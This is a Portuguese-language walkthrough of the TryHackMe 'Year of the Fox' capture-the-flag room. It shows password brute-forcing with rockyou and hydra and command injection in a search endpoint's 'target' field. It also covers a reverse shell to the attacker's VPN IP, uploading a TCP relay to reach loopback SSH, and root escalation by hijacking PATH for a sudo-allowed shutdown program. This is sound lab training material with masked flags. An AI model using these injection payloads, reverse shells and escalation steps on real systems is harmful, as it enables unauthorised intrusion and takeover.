# Year of the Fox

[Abrir a sala no TryHackMe](https://tryhackme.com/room/yotf)

A sala apresenta uma autenticação HTTP básica, uma busca de arquivos vulnerável a injeção de comandos e um SSH disponível somente no loopback do alvo. A última etapa usa um programa `shutdown` permitido por `sudo` que procura `poweroff` no `PATH`. Substitua `<IP>` pelo endereço da VM. As senhas das contas `rascal` e `fox` mudam a cada inicialização; descubra-as na sua instância.

## 1. Enumerar SMB e entrar no site

```bash
nmap -Pn -sT -sV -p 80,139,445 <IP>
smbclient -L //<IP> -N
enum4linux -a <IP>
```

O compartilhamento `yotf` aparece, mas a leitura anônima é negada. A enumeração de usuários revela `rascal` e `fox`. O site devolve `401 Unauthorized` com `WWW-Authenticate: Basic`; teste uma lista de senhas na conta `rascal`. O [verificador HTTP Basic que usamos](basic-auth-check.py) faz requisições concorrentes limitadas e interrompe a busca ao receber `200`:

```bash
python3 basic-auth-check.py http://<IP>/ rascal \
  /usr/share/wordlists/rockyou.txt --concurrency 24
curl -u 'rascal:<SENHA_WEB>' http://<IP>/
```

Se `rockyou.txt` estiver comprimido, descompacte uma cópia antes do teste. Ajuste a concorrência conforme a resposta do laboratório.

## 2. Explorar a busca e ler a flag web

A página autenticada chama `/assets/php/search.php` com um objeto JSON como `{"target":""}`. Uma busca vazia lista três arquivos. O JavaScript da página filtra caracteres especiais no navegador, mas é possível enviar a requisição diretamente ao serviço. O [cliente de busca](fox-search.py) prepara a requisição com autenticação básica:

```bash
python3 fox-search.py http://<IP> rascal '<SENHA_WEB>'
python3 fox-search.py http://<IP> rascal '<SENHA_WEB>' pwd
python3 fox-search.py http://<IP> rascal '<SENHA_WEB>' 'ls /var/www'
python3 fox-search.py http://<IP> rascal '<SENHA_WEB>' \
  'cat /var/www/web-flag.txt'
```

O programa injeta `";<COMANDO> "` no campo `target`. O comando `pwd` confirma execução dentro de `/var/www/html/assets/php`, e o arquivo em `/var/www` fornece a primeira flag.

## 3. Encaminhar o SSH interno

O serviço SSH escuta em `127.0.0.1:22` dentro da VM, portanto não aparece no Nmap externo. Para conferir isso em uma shell de `www-data`, deixe um listener aberto e acione o [cliente de conexão reversa](fox-reverse-shell.py), com o IP da sua interface VPN:

```bash
nc -lvnp 4444
python3 fox-reverse-shell.py http://<IP> rascal '<SENHA_WEB>' <VPN_IP> 4444
```

Na shell recebida, execute `id` e `ss -lnt`. Se a VM não conseguir alcançar seu listener, o encaminhamento abaixo ainda pode ser iniciado diretamente pela busca vulnerável.

Envie o [encaminhador TCP temporário](tcp-relay.py) pela mesma injeção. O cliente codifica o arquivo em base64 e grava-o em `/tmp`:

```bash
python3 fox-search.py http://<IP> rascal '<SENHA_WEB>' \
  --upload tcp-relay.py --destination /tmp/fox-relay.py
python3 fox-search.py http://<IP> rascal '<SENHA_WEB>' \
  'ls -l /tmp/fox-relay.py'
```

Execute o encaminhador por outra requisição. Essa chamada pode ficar pendente porque o programa permanece servindo conexões; mantenha o processo ativo enquanto testa o SSH:

```bash
python3 fox-search.py http://<IP> rascal '<SENHA_WEB>' \
  'python3 /tmp/fox-relay.py 2222 127.0.0.1 22'
nmap -Pn -sT -p 2222 <IP>
```

Descubra a senha atual de `fox` pela porta encaminhada e confirme a identidade ao entrar:

```bash
hydra -l fox -P /usr/share/wordlists/rockyou.txt \
  -t 8 -f ssh://<IP>:2222
ssh -p 2222 fox@<IP>
id
cat ~/user-flag.txt
```

## 4. Desviar o `PATH` de `shutdown`

```bash
sudo -l
ls -l /usr/sbin/shutdown
```

A regra permite executar `/usr/sbin/shutdown` como root sem senha. Esse arquivo chama `poweroff` sem caminho absoluto. Coloque uma cópia de `bash` com esse nome no início do `PATH` e execute o programa autorizado:

```bash
cp /bin/bash /tmp/poweroff
chmod +x /tmp/poweroff
export PATH=/tmp:$PATH
sudo /usr/sbin/shutdown
id
```

Confirme que `id` mostra UID 0. O arquivo `/root/root.txt` é uma pista; a flag real está no arquivo oculto da pasta de `rascal`:

```bash
ls -la /home/rascal
cat /home/rascal/.did-you-think-I-was-useless.root
```

Leia somente a expressão `THM{...}` no início do arquivo, desconsiderando o texto do prêmio abaixo dela.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the web flag? | `THM{Nzg...}` |
| 1 | 2 | What is the user flag? | `THM{Njg...}` |
| 1 | 3 | What is the root flag? | `THM{ODM...}` |

## Arquivos auxiliares

- [basic-auth-check.py](basic-auth-check.py) - Verifica as credenciais HTTP Basic encontradas.
- [fox-reverse-shell.py](fox-reverse-shell.py) - Prepara a conexão reversa da etapa web.
- [fox-search.py](fox-search.py) - Automatiza a enumeração da busca vulnerável.
- [tcp-relay.py](tcp-relay.py) - Encaminha a conexão TCP entre os serviços do laboratório.
